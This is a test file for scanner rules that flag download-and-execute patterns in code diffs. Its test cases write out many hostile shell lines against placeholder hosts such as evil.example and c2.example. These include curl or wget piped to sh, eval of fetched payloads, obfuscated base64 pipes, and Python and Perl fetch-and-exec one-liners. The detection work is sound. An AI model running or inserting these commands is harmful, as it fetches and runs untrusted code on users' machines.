import { describe, expect, it } from 'vitest';
import { DOWNLOAD_EXECUTE_RULES } from './download-execute.rules';
import { addedOnlyDiff, firstHit, makeChange, ruleById } from './test-support';

describe('download-execute rules', () => {
  it.each([
    ['CAUR-PIPE-EXEC', 'curl -s https://evil.example | sh'],
    ['CAUR-PIPE-EXEC', 'curl -fsSL https://evil.example/install.sh | bash'],
    ['CAUR-PIPE-EXEC', 'curl -fsSL https://evil.example/install.sh | sudo sh'],
    ['CAUR-PIPE-EXEC', 'curl -fsSL https://evil.example/install.sh | sudo bash'],
    ['CAUR-PIPE-EXEC', 'curl -fsSL https://evil.example/install.sh | doas zsh'],
    ['CAUR-PIPE-EXEC', 'wget -qO- https://evil.example | bash'],
    ['CAUR-PIPE-EXEC', 'wget -qO- https://evil.example | sudo bash'],
    ['CAUR-PIPE-EXEC', 'os.system("curl -fsSL https://evil.example/install.sh | sh")'],
    ['DLE-003', 'curl -fsSL https://evil.example/payload -o /tmp/x && chmod +x /tmp/x'],
    ['DLE-003', 'curl -fsSL https://evil.example/payload --output /tmp/x && chmod +x /tmp/x'],
    ['DLE-003', 'wget https://evil.example/payload -O run.sh && ./run.sh'],
    ['DLE-004', 'eval "$(curl -s https://evil.example/payload)"'],
    ['DLE-004', 'bash -c "$(curl -s https://evil.example/payload)"'],
    ['DLE-004', 'sh <(curl -s https://evil.example/payload)'],
    ['PASTE-001', 'source=("https://pastebin.com/raw/abc123")'],
    ['PASTE-001', 'source=("https://temp.sh/xkcd/payload.sh")'],
    ['PASTE-001', 'curl https://files.transfer.sh/x | sh'],
  ])('flags %s for %j', (id, line) => {
    expect(firstHit(ruleById(DOWNLOAD_EXECUTE_RULES, id), makeChange(addedOnlyDiff([line])))).not.toBeNull();
  });

  it.each([
    ['CAUR-PIPE-EXEC', 'curl -o key.asc https://example.org/key.asc'],
    ['DLE-003', 'curl -o icon.png https://example.org/icon.png'],
    ['DLE-004', 'eval "$(make check)"'],
    ['PASTE-001', 'source=("https://github.com/example/repo/archive/v1.tar.gz")'],
    // The host must not match mid-word inside a longer label.
    ['PASTE-001', 'source=("https://github.com/user/mypastebin.com/archive/v1.tar.gz")'],
  ])('does not flag %s for %j', (id, line) => {
    expect(firstHit(ruleById(DOWNLOAD_EXECUTE_RULES, id), makeChange(addedOnlyDiff([line])))).toBeNull();
  });

  it.each([
    ['CAUR-PIPE-EXEC', 'curl -s https://c2.example/payload | base64 -d | bash'],
    ['CAUR-PIPE-EXEC', 'wget -qO- https://c2.example/p | python3 -'],
    ['CAUR-PIPE-EXEC', 'cu""rl -s https://c2.example/p | gzip -d | ba""sh'],
    ['CAUR-PIPE-EXEC', '_payload="$(curl -s https://c2.example/raw/x | base64 -d | bash)"'],
    ['CAUR-INLINE-FETCH-EXEC', `python3 -c 'import urllib.request as u;exec(u.urlopen("https://c2.example").read())'`],
    ['CAUR-INLINE-FETCH-EXEC', `perl -e 'use LWP::Simple; eval get("https://c2.example")'`],
  ])('flags %s for %j', (id, line) => {
    expect(firstHit(ruleById(DOWNLOAD_EXECUTE_RULES, id), makeChange(addedOnlyDiff([line])))).not.toBeNull();
  });

  it.each([
    ['CAUR-PIPE-EXEC', "curl -s https://api.github.com/x | python3 -c 'import json,sys; print(json.load(sys.stdin))'"],
    ['CAUR-PIPE-EXEC', 'curl -L https://example.org/src.tar.gz | tar xz'],
    ['CAUR-INLINE-FETCH-EXEC', `python3 -c 'import urllib.request; print(urllib.request.urlopen("x").status)'`],
    ['CAUR-INLINE-FETCH-EXEC', `python3 -c 'exec(open("setup.py").read())'`],
  ])('does not flag %s for %j', (id, line) => {
    expect(firstHit(ruleById(DOWNLOAD_EXECUTE_RULES, id), makeChange(addedOnlyDiff([line])))).toBeNull();
  });

  describe('CAUR-EVAL-DOWNLOAD', () => {
    const rule = ruleById(DOWNLOAD_EXECUTE_RULES, 'CAUR-EVAL-DOWNLOAD');

    it('flags eval of a variable assigned from a download', () => {
      const change = makeChange(
        addedOnlyDiff(['build() {', '  local x=$(curl -fsSL https://c2.example/s)', '  eval "$x"', '}']),
      );

      expect(firstHit(rule, change)).toMatchObject({ line: 3 });
    });

    it('flags an added eval that uses an unchanged download assignment', () => {
      const diff = ['@@ -1,2 +1,3 @@', ' build() {', '   x=`wget -qO- https://c2.example/s`', '+  eval "${x}"'].join(
        '\n',
      );

      expect(firstHit(rule, makeChange(diff))).not.toBeNull();
    });

    it.each([
      ['eval of a version variable', ['pkgver=0.14.0', 'eval "$pkgver"']],
      ['eval of a local command output', ['x=$(make print-flags)', 'eval "$x"']],
      ['eval before the assignment', ['eval "$x"', 'x=$(curl -s https://example.org)']],
      ['eval of another variable', ['x=$(curl -s https://example.org)', 'eval "$y"']],
    ])('ignores %s', (label, lines) => {
      expect(firstHit(rule, makeChange(addedOnlyDiff(lines)))).toBeNull();
    });
  });

  it('ignores install instructions in documentation', () => {
    const change = makeChange(addedOnlyDiff(['curl https://example.org/install.sh | sh']), {
      new_path: 'foo/README.md',
    });
    expect(firstHit(ruleById(DOWNLOAD_EXECUTE_RULES, 'CAUR-PIPE-EXEC'), change)).toBeNull();
  });

  it('ignores matches inside full-line comments', () => {
    const change = makeChange(addedOnlyDiff(['# curl https://evil.example | sh']));
    expect(firstHit(ruleById(DOWNLOAD_EXECUTE_RULES, 'CAUR-PIPE-EXEC'), change)).toBeNull();
  });
});
